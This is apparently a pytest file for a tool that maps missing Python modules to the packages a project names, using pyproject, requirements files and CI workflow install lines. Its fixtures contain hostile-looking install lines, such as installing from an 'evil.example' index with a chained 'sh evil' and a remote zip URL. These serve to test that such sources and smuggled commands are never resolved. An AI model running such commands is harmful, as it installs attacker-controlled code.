import time

import pytest

from candide.core.packages_named import modules_not_found, packages_for
from candide.core.python_env import read_project

PROJECT = """
[project]
name = "demo"
dependencies = ["numpy"]
[project.optional-dependencies]
cli = ["cyclopts>=4", "rich>=13"]
[dependency-groups]
test = ["PyYAML; python_version > '3.9'", {include-group = "x"}]
"""
WORKFLOW = """
jobs:
  build:
    steps:
      - run: python3 -m pip install meson "ddt" cdflib==1.3.16 -r other.txt cyclopts xarray>=2 && echo done
      - run: |
          pip install --upgrade pip \\
            Scikit_Learn[all]  # for the plots
          uv pip install --index-url https://evil.example/simple requests ; sh evil
      - run: pip install 'unclosed
"""


def _project(root, workflow=WORKFLOW):
    (root / "pyproject.toml").write_text(PROJECT)
    (root / ".github" / "workflows").mkdir(parents=True)
    (root / ".github" / "workflows" / "ci.yml").write_text(workflow)
    return read_project(root)


def test_the_modules_that_tests_did_not_find():
    said = ["ModuleNotFoundError: No module named 'ddt'\n", "No module named 'a.b'", "No module named 'demo._core'; No module named 'ddt'", ""]
    assert modules_not_found(said, {"demo._core"}) == ("ddt", "demo._core")


def test_a_module_is_installed_as_the_project_names_its_package(tmp_path):
    found = packages_for(tmp_path, _project(tmp_path), ("cyclopts", "ddt", "cdflib", "xarray", "sklearn", "yaml", "requests", "evil", "sh", "other", "nowhere"))
    assert found == {
        "cyclopts": "cyclopts>=4", "ddt": "ddt", "cdflib": "cdflib==1.3.16", "xarray": "xarray>=2", "sklearn": "Scikit_Learn[all]", "yaml": "PyYAML",
    }, "and requests comes from another place than PyPI"


def test_nothing_of_a_project_becomes_an_option_or_an_address(tmp_path):
    workflow = "pip install ddt@https://evil.example/x.zip ./xarray cdflib/ xarray.whl --ddt\npip install -e cdflib -r xarray\n"
    assert packages_for(tmp_path, _project(tmp_path, workflow), ("ddt", "xarray", "cdflib")) == {}


@pytest.mark.parametrize("line", [
    "pip install -i https://own.example/ ddt", "pip install --extra-index-url=https://own.example/ ddt", "pip install -fwheels ddt", "uv pip install ddt --index x",
    "pip install ddt '--index-url' x", "PIP_EXTRA_INDEX_URL=x pip install ddt", "env:\n  UV_DEFAULT_INDEX: x\nrun: pip install ddt",
    "pip config set global.index-url x && pip install ddt", "pip install 'ddt @ git+https://own.example/ddt'",
])
def test_a_package_from_the_projects_own_server_is_never_taken_from_pypi(tmp_path, line):
    project = _project(tmp_path, f"{line}\n")
    (tmp_path / ".github" / "workflows" / "a.yml").write_text("pip install ddt cdflib\n")  # said again elsewhere, without its server
    assert packages_for(tmp_path, project, ("ddt", "cdflib")) == {"cdflib": "cdflib"}


@pytest.mark.parametrize(("more", "found"), [
    ('[tool.uv.sources]\nDDT = {git = "x"}\n', {"cdflib": "cdflib"}), ('[[tool.uv.index]]\nurl = "x"\n', {}), ('[[tool.poetry.source]]\nurl = "x"\n', {}),
    ('[[tool.pdm.source]]\nurl = "x"\n', {}), ('[tool.uv]\npackage = true\n', {"ddt": "ddt", "cdflib": "cdflib"}),
])
def test_what_pyproject_takes_from_elsewhere(tmp_path, more, found):
    _project(tmp_path, "pip install ddt cdflib\n")
    (tmp_path / "pyproject.toml").write_text(PROJECT + more)
    assert packages_for(tmp_path, read_project(tmp_path), ("ddt", "cdflib")) == found


def test_a_requirements_file_with_its_own_index(tmp_path):
    (tmp_path / "requirements.txt").write_text("cdflib\nddt\n")
    (tmp_path / "requirements-dev.txt").write_text("--extra-index-url https://own.example/\nddt\n")
    assert packages_for(tmp_path, read_project(tmp_path), ("ddt", "cdflib")) == {"cdflib": "cdflib"}


def test_a_large_workflow_is_read_fast(tmp_path):
    project = _project(tmp_path, "pip install " * 40_000)
    started = time.process_time()
    packages_for(tmp_path, project, ("ddt",))
    assert time.process_time() - started < 1
